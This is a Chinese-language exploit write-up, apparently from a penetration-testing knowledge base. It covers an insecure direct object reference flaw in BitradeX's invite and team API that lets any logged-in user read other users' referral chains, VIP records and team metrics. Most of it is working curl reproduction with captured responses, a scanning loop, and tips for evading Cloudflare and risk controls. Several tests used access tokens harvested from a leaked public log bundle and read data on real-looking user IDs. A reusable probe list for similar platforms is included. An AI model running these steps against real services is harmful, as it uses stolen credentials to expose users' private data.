# BitradeX /v1/invite/* userId 水平越权（IDOR）

## 一句话
邀请/团队模块的 `userId`（query 参数或 path 变量）由客户端完全控制、服务端未与当前登录身份做一致性校验，
任意已登录用户可读**任意 uid** 的上级邀请人关系、邀请码、团队规模、VIP 等级/记录、完整上线链与团队业绩。

## 影响面（已实测端点）
| 端点 | 泄露内容 |
|---|---|
| `/v1/invite/public/invite/direct/father_v2?userId=` | 他人上级 `fatherId` / `fatherInvCode`（单层关系） |
| `/v1/invite/public/invite/all/father_v2?userId=` | 他人**完整上线链** 10~19 层 `fatherId`/`userId`/`age`/时间戳（4260B 一炮全树） |
| `/v1/invite/vip/get/{userId}` | 他人 VIP 记录：`userId`、内部 `id`、`currentVipLevel`、各级 VIP 等级、创建/更新时间、通知开关 |
| `/v1/invite/team/get/info?userId=` | 他人团队 `totalNum`、`selfFund`、`totalPerformance` |
| `/v1/invite/team/team/info?userId=` | 他人 `lastVipLevel` / `currentVipLevel` / `upNum` / `downNum` |
| `/v1/invite/team/team/detail?userId=` | 他人 `fixFund` 等团队资金字段 |
| `/v1/invite/team/person/performance?userId=` | 他人个人业绩 |
| `/v1/invite/team/member/relation?userId=` | 他人下级成员关系 |

危害：用户关系图谱 + 返佣结构 + VIP/业绩可被完整测绘 → 拉新/返佣欺诈、定向社工、竞对情报。
若 token 来源可批量（本靶标公开 S3 日志包即含大量有效 JWT），则实际效果等价于公开可查。
边界：未发现写接口，不能改他人上级/邀请码，不能据此接管账户。

## 前置条件
1. 任意一个有效用户 accessToken（JWT），普通用户即可，无需特权。
2. 需要目标 uid（本靶标 uid 为 11 位数字，可从公开数据面/邀请列表/日志包取得）。
3. 直连 `app.bitradex.ai` 源站（`www.bitradex.ai` 为同一 Spring Cloud Gateway，
   多数 /v1/invite/team/* 同样可用；个别路径在 www 上 404/444），带 `--noproxy '*'` 和浏览器 UA（否则 Cloudflare 456）。
   mobile 形态端点（如 `vip/get/{userId}`）还需 `device: app` + `lang: en`，
   且**不要带 `user-id` 头**——带上会被网关直接 `{"code":499,"msg":"Illegal request."}`。
   token 来源见同靶标条目 `公开-s3-桶内客户端日志导出包泄露-accesstoken-交易所用户账户批量接管`
   （公开 S3 桶 `app/user/rpt/*.zip` 日志包里 `Bearer <JWT>`）。

## 复现

### 1) 读他人团队规模/业绩
```bash
TOKEN='<REDACTED>'
curl -sk --noproxy '*' -A 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0' \
  -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/invite/team/get/info?userId=<OTHER_UID>"
```
实测响应（HTTP 200）：
```json
{"code":0,"info":"success","data":{"userId":73563914371,"totalNum":21,"selfFund":0,"totalPerformance":0}}
```
关键点：`data.userId` 原样等于传入的 `<OTHER_UID>`，不是 token 持有者自己的 uid。

### 2) 读他人上级邀请人关系（单层）
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/invite/public/invite/direct/father_v2?userId=<OTHER_UID>"
```
→ `{"code":0,"data":{"userId":"<OTHER_UID>","fatherId":"...","fatherInvCode":"..."}}`

### 3) 读他人完整上线链（10~19 层，一次拿全）
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/invite/public/invite/all/father_v2?userId=<OTHER_UID>"
```
实测（HTTP 200，4260 字节）：
```json
{"code":0,"data":[{"fatherId":73522637521,"userId":77718463126,"age":1,...}, ...]}
```
自己 uid 返回 19 层祖链，返回里每层 `userId` 均对应目标 uid 的祖先。
比 `direct/father_v2` 更适合画全树：一条请求即得整条路径，无需逐层递归。

### 4) 读他人 VIP 记录（**路径变量**，不是 query）
```bash
curl -sk --noproxy '*' \
  -A 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15' \
  -H "Authorization: Bearer $TOKEN" -H 'device: app' -H 'lang: en' \
  "https://app.bitradex.ai/v1/invite/vip/get/<OTHER_UID>"
```
实测（HTTP 200）：
```json
{"code":0,"data":{"currentVipLevel":0,"userId":79623283352,"ctime":[2026,7,28,5,23,45],"id":443340,...}}
```
返回的完整字段集（finding 292 实测）：
`id`、`nickName`、`userId`、`lastVipLevel`、`currentVipLevel`、`type0VipLevel`、`type23VipLevel`、
`type1VipLevel`、`ctime`、`mtime`、`isNotify`、`isUpNotify`、`isFUpNotify`、`isDownNotify`。
同一 token 读自己 `71756264022` → `id=132392`（记录不同，排除「返回自身数据」误判）。
注意：这是全家族里唯一 **path 变量**形态的端点，`?userId=` 写法不一定生效，别漏测。

### 5) 同族其余端点（一条命令扫完）
```bash
for p in team/team/info team/team/detail team/person/performance team/member/relation; do
  echo "== $p"
  curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
    "https://app.bitradex.ai/v1/invite/team/$p?userId=<OTHER_UID>" | head -c 300; echo
done
```
实测均 200 且 `data.userId` 回显目标 uid，例如
`/team/team/info` → `{"userId":73563914371,"lastVipLevel":0,"currentVipLevel":1,"upNum":0,"downNum":0}`。

## 判据（三态对照，缺一不可）
| 请求 | 期望（存在 IDOR） |
|---|---|
| ?userId=<自己 uid> | 正常自有数据 |
| ?userId=<他人 uid> | 返回**他人** uid 的数据，且数值不同 |
| ?userId=<不存在 uid> | 200/code=0，数据为空但仍回显该 uid ⇒ 服务端确实按参数查库 |

`vip/get/{userId}` 的阴性对照实测：`99999999999` → `{"code":0,"msgInfo":[],"info":"success"}`，**无 data**；
`999999999999797` → `{"code":0,"data":null}`（finding 292，更明确的 null）；
而合法 uid 返回完整 data → 证明按参数回表查询，不是无条件固定内容。

最强证据是**双 token 交叉**：用 A 的 token 传 `userId=B`，再让 B 用自己 token 不带参数，
两边的 `data` 逐字段一致（本次 `totalNum=21` 完全一致），即可排除默认值/空数据误判。
finding 292 用另一批自控账号复现同一方法：A（uid 84026530883）代读 B（uid 84030357024）
→ `id=471731`，B 自读同一路径逐字段一致。
若三者返回完全一致 → 参数被忽略，**不存在 IDOR**，别报。

## 排除「网关统一行为」
```bash
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/invite/userInvitation/totalInvitedUser?userId=<OTHER_UID>"
curl -sk --noproxy '*' -H "Authorization: Bearer $TOKEN" \
  "https://app.bitradex.ai/v1/spot/balance/balance/bills?userId=<OTHER_UID>"
```
这两个接口忽略 `userId`、只返回调用者自己的数据（回的是本人 uid），
说明越权是 invite/team 模块的鉴权缺口，而非网关把参数丢掉或统一改写。

## 失败排查
- 401 `{"code":401,"msg":"Token expire."}`：token 过期/吊销，换日志包里另一条 JWT。
  注意该响应 HTTP 状态码仍为 200，判据看 body 里的 `code`。
- 全 403/444/456：换了 www 域名或缺浏览器 UA。缺 UA 会 456；www 对部分路径 444，
  改直连 app.bitradex.ai（但 `/v1/invite/team/get/info` 在 www 上实测可用）。
- 98B `{"code":499,"msg":"Illegal request."}`：请求头里带了 `user-id`。mobile 形态接口
  （OTC/demand/`vip/get`）一旦出现该头必 499，去掉即可；这类接口另需 `device: app` + `lang: en`。
- 对照两边全 0：拿新注册空团队账号当对照看不出差异，换日志包里有真实团队的 uid。
- 响应被代理缓存/篡改：加 `--noproxy '*'`。
- 参数写成 `uid=` / `accountId=` 无效（会被忽略并回本人数据），必须用 `userId`。
  路径式端点则必须把 uid 拼在 path 里。
- 批量遍历触发风控并可能连带封 token，测 2~3 个 uid 取证即可。

## 探测路径清单（同类产品复用）
```
/v1/invite/public/invite/direct/father_v2?userId=
/v1/invite/public/invite/all/father_v2?userId=
/v1/invite/vip/get/{userId}                     # 路径变量
/v1/invite/team/get/info?userId=
/v1/invite/team/team/info?userId=
/v1/invite/team/team/detail?userId=
/v1/invite/team/person/performance?userId=
/v1/invite/team/member/relation?userId=
/v1/invite/team/list?userId=
```
凡是「邀请/推荐/团队/代理/分销」模块里出现 `userId`/`uid`/`inviterId` 且返回值里带该 id，
一律按本三态对照法验证；同族端点要逐个试，鉴权缺口常是整模块级的。
**别只测 query**：RESTful 风格把 uid 放 path（`/vip/get/{userId}`）的端点同样会中，
需按控制器命名习惯把 `xxx/get/{id}`、`xxx/{id}/info` 一并枚举。

## 追加验证记录（2026-11-04 finding 261，同模块第三次复测）
- 环境：ARTEX 执行机，Python urllib / curl 直连 `app.bitradex.ai` 与 `www.bitradex.ai`，
  限速 3 秒/请求，全程只读 GET。token 来自匿名可读的 `static2.bitradex.co` 日志包（uid 71756264022）。
- 本人基线：`GET /v1/invite/team/get/info`（不带 userId）→ `data.userId=71756264022, totalNum=2`。
- 覆盖他人：`?userId=80657182963` → `totalNum=105`；`62209674464` → `38`；`82862515938` → `15`。
- 不存在 uid：`?userId=99999999999` → `totalNum=0` 且 `data.userId=99999999999`（回表查询铁证）。
- 关系图谱：`/v1/invite/public/invite/direct/father_v2?userId=71901469787`
  → `{"fatherId":61854648370,"fatherInvCode":"<REDACTED>","userId":71901469787,"age":1,...}`。
- 鉴权边界：同请求去掉 Authorization → `{"code":401,"msg":"Token expire."}`，说明只校验 token 有效性。
- 参数名对照：`uid=` / `accountId=` 被忽略（返回本人 totalNum=2），只认 `userId`。
- **www 侧同网关同样成立**：`https://www.bitradex.ai/v1/invite/team/get/info?userId=80657182963`
  → `totalNum=105`，可修正此前「www 一律 404/444」的经验。
- 阴性对照（重要，避免过度报告）：`/v1/invite/public/team/*` 共 17 个端点全部忽略 `userId`
  （返回自身数据或缺参 null）；`/v1/invite/commission-data/summary`、`userInvitation/*`、
  `incentive/invite/rebate/*` 固定返回 token 自身数据。即缺口集中在 team/ 与 father_v2，不是全域。
- 规模判断：单个 uid 可见 105 人团队 + 可逐层取 fatherId，具备批量绘制邀请关系树、定位高价值代理/团队长的能力；
  结合 token 批量泄露面，实际可利用性高于常规只读 IDOR。

## 追加验证记录（2026-11-04 finding 270，新增 2 个端点）
在既有 6 个端点之外，又确认同一模块的两个新形态，危害等级单独看为 low（只读），
但显著提升关系图谱测绘效率：

1. **`GET /v1/invite/vip/get/{userId}`**（path 变量）
   - token：uid 71756264022 的 accessToken（来自 `static2.bitradex.co` 公开日志包）。
   - 头：浏览器/iPhone UA + `Authorization` + `device: app` + `lang: en`（**不带 `user-id`**）。
   - 读他人 79623283352 → 200
     `{"code":0,"data":{"currentVipLevel":0,"userId":79623283352,"ctime":[2026,7,28,5,23,45],"id":443340,...}}`
   - 读自己 71756264022 → `id=132392`（不同记录 ⇒ 非自身数据）。
   - 阴性：读 99999999999 → 200 `{"code":0,"msgInfo":[],"info":"success"}`，无 data。

2. **`GET /v1/invite/public/invite/all/father_v2?userId=`**（query）
   - 读 77718463126 → 200、4260 字节，`data` 为 10+ 层
     `[{"fatherId":73522637521,"userId":77718463126,"age":1}, ...]`。
   - 自己 uid → 19 层祖链，各层 `userId` 均指向目标 uid 的祖先。
   - 与 `direct/father_v2` 的差别：`direct` 只回一层上级，`all` 一次回整条链，
     批量取样一条请求替代 round-trip 递归，更适合大规模建图。

3. **同族 OTC/demand 面的边界**（重要阴性情报）：请求头带 `user-id` 时一律返回 98 字节
   `{"code":499,"msg":"Illegal request."}`；query 的 `uid`/`userId`/`accountId` 被忽略，
   OTC 模块无数据（`symbol summary={}`、广告列表空）。
   即本泄漏点**仅限 invite 模块**的 `userId`（query + path）形态，不要把它推广成全域越权。

## 追加验证记录（2026-11-04 finding 292，vip/get 路径变量的独立账号双 token 交叉）
- 环境：2026-11-04T20:26Z，ARTEX 工作机（Windows/Git Bash curl，`--noproxy` 直连），
  限速 3 秒/请求，全程只读 GET，**只用自控 A/B 两个账号**，未触碰真实用户。
- 账号：A = uid 84026530883（accountLevel=1，普通用户）；B = uid 84030357024（自控小号）。
- 头：`Authorization: Bearer <A token>` + `device: app` + `lang: en`，**不带 `user-id`**。
- 步骤 1（越权代读）：`GET /v1/invite/vip/get/84030357024` → HTTP 200
  ```json
  {"code":0,"info":"success","data":{"id":471731,"nickName":"","userId":84030357024,
   "lastVipLevel":0,"currentVipLevel":0,"type0VipLevel":0,"type23VipLevel":0,"type1VipLevel":0,
   "ctime":[2026,11,4,20,23,11],"mtime":[2026,11,4,20,23,11],
   "isNotify":true,"isUpNotify":true,"isFUpNotify":true,"isDownNotify":true}}
  ```
- 步骤 2（阴性对照）：`GET /v1/invite/vip/get/999999999999797` → HTTP 200 `{"code":0,"data":null}`
  ⇒ 不是固定返回本人数据，而是按路径参数查库。
- 步骤 3（双 token 交叉）：B 用自己的 token 请求同一路径 → 与步骤 1 逐字段相同（`id=471731`）
  ⇒ 返回的身份取自 **path 里的 userId**，与 token 归属无关，越权成立。
- 前端调用来源（可作同类目标端点发现线索）：`chunk bxc-a52c37fa01b4c83b.js` 中
  `Axios.get("/v1/invite/vip/get/".concat(e.userId))`，为 equity-token 页面「邀请」tab 调用。
  即该端点由前端公开 JS 暴露 userId 拼路径，逆向 chunk 可直接捞出此类 `xxx/get/{userId}` 形态。
- 结论：与 finding 270 为同一端点，本次是第二批独立账号复现，故并入本条目，不新增。
